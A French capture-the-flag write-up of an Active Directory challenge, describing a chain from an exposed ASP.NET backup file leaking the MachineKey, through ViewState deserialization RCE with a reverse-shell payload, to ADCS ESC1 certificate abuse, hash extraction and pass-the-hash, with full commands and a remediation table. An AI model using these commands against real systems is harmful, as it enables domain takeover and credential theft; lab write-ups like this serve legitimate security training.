# 610Towerhacking

| Champ | Valeur |
|-------|--------|
| **Catégorie** | Active Directory |
| **Points** | 500 |
| **Difficulté** | INSANE |
| **Auteur** | 610s |

## Description

Application web ASP.NET déployée dans un domaine Active Directory avec un service ADCS (Active Directory Certificate Services) mal configuré. L'objectif est d'obtenir les privilèges Administrateur de domaine.

## Concept clé

Deux vulnérabilités en chaîne :

1. **Exposition du MachineKey ASP.NET** via un fichier de sauvegarde accessible publiquement → RCE par ViewState forgé
2. **ADCS ESC1** : template de certificat `NDHUserAuth` autorisant `ENROLLEE_SUPPLIES_SUBJECT` → usurpation d'identité de l'Administrateur

## Reconnaissance

### Étape 1 - Énumération de la surface web

```bash
# Scanner les ports de la cible
nmap -sV -p 80,443,8080 <IP_CIBLE>

# Énumérer les fichiers et répertoires cachés
gobuster dir -u http://<IP_CIBLE>/ -w /usr/share/wordlists/dirb/common.txt -x bak,bk,old,txt

# Résultat clé :
# /Global.asax.bak  [Status: 200]
```

### Étape 2 - Lecture du fichier de sauvegarde

```bash
curl http://<IP_CIBLE>/Global.asax.bak
```

Le fichier contient en clair les clés cryptographiques ASP.NET :

```xml
<machineKey
  validationKey="DEADBEEF...CAFE0001"
  decryptionKey="0011223344556677..."
  validation="SHA1"
  decryption="AES" />
```

### Étape 3 - Mode debug

```text
http://<IP_CIBLE>/?debug=true
```

Révèle les chemins internes, la version .NET et les assemblies chargées.

## Exploitation

### Phase 1 - RCE via ViewState forgé

Avec le MachineKey en main, générer un payload ViewState malveillant à l'aide de **ysoserial.net** :

```powershell
# Sur une machine Windows avec ysoserial.net
ysoserial.exe -p ViewState `
  -g TypeConfuseDelegate `
  -c "powershell -enc <BASE64_REVERSE_SHELL>" `
  --validationalg="SHA1" `
  --validationkey="DEADBEEF...CAFE0001" `
  --decryptionalg="AES" `
  --decryptionkey="0011223344556677..." `
  --islegacy `
  --isdebug
```

Envoyer la requête POST avec le ViewState forgé :

```bash
curl -s -X POST http://<IP_CIBLE>/default.aspx \
  -d "__VIEWSTATE=<PAYLOAD_BASE64_URLENCODE>"
```

> Résultat : shell en tant que `IIS APPPOOL\DefaultAppPool`

### Phase 2 - Escalade via ADCS ESC1

Depuis le shell obtenu, énumérer les templates ADCS :

```bash
# Depuis le shell sur la cible
certipy find -u <USER>@<DOMAINE> -p <PASSWORD> -dc-ip <DC_IP> -stdout
```

Identifier le template vulnérable :

```text
Template: NDHUserAuth
  - msPKI-Certificate-Name-Flag: ENROLLEE_SUPPLIES_SUBJECT
  - Enrollment Rights: Domain Users
  - EKU: Client Authentication
```

Demander un certificat en usurpant l'Administrateur :

```bash
certipy req \
  -u <USER>@<DOMAINE> \
  -p <PASSWORD> \
  -dc-ip <DC_IP> \
  -target <CA_HOST> \
  -ca <NOM_CA> \
  -template NDHUserAuth \
  -upn administrator@<DOMAINE>
```

Authentification avec le certificat et extraction du hash NTLM :

```bash
certipy auth \
  -pfx administrator.pfx \
  -dc-ip <DC_IP>

# → Hash NTLM de l'Administrateur récupéré
```

Pass-the-Hash pour obtenir un shell Administrateur :

```bash
impacket-secretsdump \
  -hashes :<NTLM_HASH> \
  administrator@<DC_IP>

impacket-psexec \
  -hashes :<NTLM_HASH> \
  administrator@<DC_IP>
```

## Remédiation

| Vulnérabilité | Correctif |
|---------------|-----------|
| Fichier `.bak` exposé | Supprimer `Global.asax.bak` du webroot ; configurer IIS pour refuser les extensions `.bak`, `.old`, `.bk` |
| MachineKey compromis | Rotation immédiate des clés dans `web.config` ; ne jamais versionner les secrets |
| ADCS ESC1 | Désactiver `ENROLLEE_SUPPLIES_SUBJECT` sur tous les templates accessibles aux utilisateurs ; auditer avec Certipy régulièrement |
| Principe du moindre privilège | Le pool IIS ne doit pas avoir de droits d'enrôlement ADCS |

## Outils utilisés

- `nmap` - scan de ports
- `gobuster` - énumération web
- `ysoserial.net` - génération de payload ViewState
- `Certipy` - exploitation ADCS
- `impacket` (secretsdump, psexec) - post-exploitation AD

## Flag

```text
NDH{...}
```
